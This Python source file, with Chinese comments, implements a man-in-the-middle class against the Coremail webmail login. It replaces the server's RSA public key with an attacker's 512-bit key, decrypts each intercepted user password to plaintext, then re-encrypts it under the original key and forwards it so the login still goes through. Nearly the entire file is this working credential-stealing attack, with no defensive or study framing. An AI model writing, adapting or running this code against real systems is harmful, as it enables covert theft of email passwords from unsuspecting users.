import base64
import json
import os
from urllib.parse import urlparse, parse_qs
from cryptography.hazmat.primitives.asymmetric import rsa, padding


def int_to_hex(x: int) -> str:
    """将整数转换为小写十六进制字符串（不带 '0x' 前缀）"""
    return format(x, 'x')

def hex_to_int(s) -> int:
    """将十六进制字符串（无前缀）转换为整数"""
    return int(s, 16)

def generate_rsa_keypair(key_size=512):
    """生成 RSA 密钥对，返回 (私钥对象, 公钥对象)"""
    private_key = rsa.generate_private_key(
        public_exponent=65537,
        key_size=key_size
    )
    public_key = private_key.public_key()
    return private_key, public_key

def save_keys_to_json(filepath, private_key):
    """将 RSA 私钥参数保存为 JSON 文件，格式：{n, e, d, p, q} 均为十六进制字符串"""
    # 获取私钥的数字参数
    priv_numbers = private_key.private_numbers()
    pub_numbers = private_key.public_key().public_numbers()

    data = {
        "n": int_to_hex(pub_numbers.n),
        "e": int_to_hex(pub_numbers.e),
        "d": int_to_hex(priv_numbers.d),
        "p": int_to_hex(priv_numbers.p),
        "q": int_to_hex(priv_numbers.q)
    }
    with open(filepath, 'w') as f:
        json.dump(data, f, indent=2)  # 使用缩进便于阅读
    # print(f"RSA 密钥参数已保存至 {filepath}")


def generate_and_save_keypair(filepath: str, key_size: int = 512):
    """生成 RSA 密钥对，保存参数到 JSON，返回私钥对象"""
    private_key = rsa.generate_private_key(
        public_exponent=65537,
        key_size=key_size
    )
    # 提取参数
    priv_numbers = private_key.private_numbers()
    pub_numbers = private_key.public_key().public_numbers()
    data = {
        "n": int_to_hex(pub_numbers.n),
        "e": int_to_hex(pub_numbers.e),
        "d": int_to_hex(priv_numbers.d),
        "p": int_to_hex(priv_numbers.p),
        "q": int_to_hex(priv_numbers.q)
    }
    with open(filepath, 'w') as f:
        json.dump(data, f, indent=2)
    # print(f"生成新密钥对并保存至 {filepath}")
    return private_key


def load_key_from_json(filepath):
    """从 JSON 文件加载 RSA 参数，重建私钥对象"""
    with open(filepath, 'r') as f:
        data = json.load(f)
    # 十六进制字符串转整数
    n = hex_to_int(data["n"])
    e = hex_to_int(data["e"])
    d = hex_to_int(data["d"])
    p = hex_to_int(data["p"])
    q = hex_to_int(data["q"])

    # 计算其他必需参数：dp, dq, 和 iqmp（即 q^{-1} mod p）
    # 这些参数对于 reconstructing 私钥是必需的，cryptography 要求提供
    dp = d % (p - 1)
    dq = d % (q - 1)
    # 计算 q 模 p 的逆元
    iqmp = pow(q, -1, p)   # Python 3.8+ 支持

    # 重建私钥数字结构
    priv_numbers = rsa.RSAPrivateNumbers(
        p=p, q=q, d=d, dmp1=dp, dmq1=dq, iqmp=iqmp,
        public_numbers=rsa.RSAPublicNumbers(e=e, n=n)
    )
    private_key = priv_numbers.private_key()
    return private_key

def get_or_generate_rsa_key(filepath: str, key_size: int = 512):
    """若文件存在则读取，否则生成并保存"""
    if os.path.exists(filepath):
        return load_key_from_json(filepath)
    else:
        return generate_and_save_keypair(filepath, key_size)



def extract_sid(url: str) -> str:
    parsed = urlparse(url)
    sid = parse_qs(parsed.query).get('sid', [None])[0]
    return sid


def test_cipher(private_key,  enc_password):
    enc_password_int = int.from_bytes(enc_password, 'big')
    print("enc", int_to_hex(enc_password_int))
    priv_numbers = private_key.private_numbers()
    print("priv", int_to_hex(priv_numbers.public_numbers.n), int_to_hex(priv_numbers.d))
    password_int = pow(enc_password_int, priv_numbers.d, priv_numbers.public_numbers.n)
    print("pass_int", int_to_hex(password_int))

class MitmCoremail:
    name = "Coremail"
    ori_keys = {}
    def __init__(self):
        current_dir = os.path.dirname(os.path.abspath(__file__))
        json_file = os.path.join(current_dir, "rsa_params.json")
        # json_file = "rsa_params.json"
        self.private_key = get_or_generate_rsa_key(json_file, key_size=512)
        self.public_key = self.private_key.public_key()
        self.state = 0

    def process_client(self, client_data, conn=None):
        if self.state != 1:
            raise ValueError("此连接还未进行密钥初始化")
        data = json.loads(client_data)
        enc_password = base64.b64decode(data["password"], validate=False)
        password = self.private_key.decrypt(enc_password, padding.PKCS1v15())

        sid = extract_sid(conn.path)
        ori_key = self.ori_keys[sid]
        public_numbers = rsa.RSAPublicNumbers(e=65537, n=hex_to_int(ori_key))
        public_key = public_numbers.public_key()

        re_enc_password = public_key.encrypt(password, padding.PKCS1v15())
        forward_password = base64.b64encode(re_enc_password)

        data["password"] = password.decode('utf-8')
        info_data = json.dumps(data, separators=(',', ':'))
        data["password"] = forward_password.decode('utf-8')
        forward_data = json.dumps(data, separators=(',', ':')).encode('utf-8')

        return info_data, forward_data


    def process_server(self, server_data, conn=None):
        data = json.loads(server_data)
        ori_key = data["var"]["key"]["n"]
        sid = data["var"]["sid"]
        self.ori_keys[sid] = ori_key
        data["var"]["key"]["n"] = int_to_hex(self.public_key.public_numbers().n)
        modify_data = json.dumps(data, separators=(',', ':'))
        modify_data = modify_data.replace('{', '{\n').replace(',', ',\n')
        proceed_data = modify_data.encode('utf-8')
        self.state = 1
        return modify_data, proceed_data

